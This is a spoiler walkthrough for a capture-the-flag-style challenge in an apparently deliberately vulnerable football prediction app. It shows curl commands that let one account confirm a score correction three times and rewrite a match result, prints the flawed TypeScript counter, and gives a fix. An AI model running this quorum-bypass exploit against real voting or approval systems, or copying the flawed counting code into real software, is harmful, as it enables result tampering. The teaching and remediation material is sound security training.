# Fixing the table (`leaderboard-tampering`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 4★ · **Category:** business-logic · **OWASP:** A06:2025 · **CWE:** CWE-837 (Improper Enforcement of a Single, Unique Action), CWE-602 (Client-Side Enforcement of Server-Side Security)

## Goal

Change the result of a finished match, and so the leaderboard, without three different managers agreeing on it.

## Walkthrough

All requests use the API at `http://127.0.0.1:3000` (the full stack; use `:3001` for `npm run dev`). One manager is enough.

1. Register, and pick a finished match that people predicted:

   ```bash
   B=http://127.0.0.1:3000
   TOKEN=$(curl -s $B/api/auth/register -H 'Content-Type: application/json' \
     -d '{"username":"table_fixer","email":"fixer@example.test","password":"fix-the-table-1"}' | jq -r .token)
   curl -s "$B/api/leaderboard" | jq -c '.items[:3][] | {username, points}'
   curl -s "$B/api/fixtures?league=premier-league&status=finished&page_size=5" | jq -c '.items[] | {id, home_goals, away_goals}'
   curl -s "$B/api/fixtures/<fixture>/predictions" | jq -c '.items[] | {manager: .manager.username, home_goals, away_goals, points}'
   ```

2. **Recon.** In the app, open *Predictions*, choose a past matchday and press *Wrong score?* on a match. Propose a score and confirm it once. The *Confirm* button disappears, and the counter says 1 of 3. The network tab shows a request with no body: `POST /api/corrections/<id>/confirm`.

3. Without the app, propose the score that suits you:

   ```bash
   ID=$(curl -s $B/api/corrections -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
     -d '{"fixture_id":<fixture>,"home_goals":7,"away_goals":0}' | jq .id)
   ```

4. **Confirm it three times yourself:**

   ```bash
   for i in 1 2 3; do
     curl -s -X POST $B/api/corrections/$ID/confirm -H "Authorization: Bearer $TOKEN" \
       | jq -c '{applied, confirmations: .correction.confirmations}'
   done
   # {"applied":false,"confirmations":1}
   # {"applied":false,"confirmations":2}
   # {"applied":true,"confirmations":3}
   ```

The match now ended 7–0, its predictions have been scored again, and the leaderboard has moved. Repeat it on other matches to decide who wins the season.

## Why it works

The rule is "three managers agree". The code in `apps/api/src/routes/corrections.ts` implements "three confirmations arrive":

```ts
// VULN(leaderboard-tampering)
await client.query('INSERT INTO score_correction_confirmations (correction_id, manager_id) VALUES ($1, $2)', [id, user.id]);
const { rows: counted } = await client.query(
  'UPDATE score_corrections SET confirmations = confirmations + 1 WHERE id = $1 RETURNING confirmations', [id]);
if (counted[0].confirmations >= CONFIRMATIONS_NEEDED) { /* change the result, rescore everyone */ }
```

The server knows who confirmed, and even tells the page (`confirmed_by_me`), but only the page acts on it, by hiding the button. Every request is authenticated, valid and well-formed, so there is nothing for input validation or a scanner to catch: the flaw is in the rule itself.

The row lock and the transaction are correct. They stop two simultaneous confirmations from applying a correction twice, but not the same person from confirming twice.

The solve fires when a correction is applied with fewer than three distinct managers behind it.

## How to fix it

Let the database enforce one confirmation per manager, and count managers instead of requests:

```sql
ALTER TABLE score_correction_confirmations ADD UNIQUE (correction_id, manager_id);
```

```ts
const { rowCount } = await client.query(
  `INSERT INTO score_correction_confirmations (correction_id, manager_id) VALUES ($1, $2)
   ON CONFLICT DO NOTHING`, [id, user.id]);
if (!rowCount) throw conflict('You already confirmed this correction', 'ALREADY_CONFIRMED');
const { rows } = await client.query(
  'SELECT count(*)::int AS n FROM score_correction_confirmations WHERE correction_id = $1', [id]);
```

Even then, one person can register three accounts, because sign-up is free. For a decision that matters, also:

- Leave the proposer out of the count, and people who gain from the change (here, anyone with a prediction on the match).
- Require established accounts, or a moderator's approval.
- Keep a history of changes, so that a bad one can be undone.

When you review a quorum, vote, coupon or "once per user" rule, ask what the counter really counts.

## References

- OWASP Top 10:2025: <https://owasp.org/Top10/2025/>
- CWE-837: Improper Enforcement of a Single, Unique Action: <https://cwe.mitre.org/data/definitions/837.html>
- CWE-602: Client-Side Enforcement of Server-Side Security: <https://cwe.mitre.org/data/definitions/602.html>
- PortSwigger Web Security Academy — Business logic vulnerabilities: <https://portswigger.net/web-security/logic-flaws>
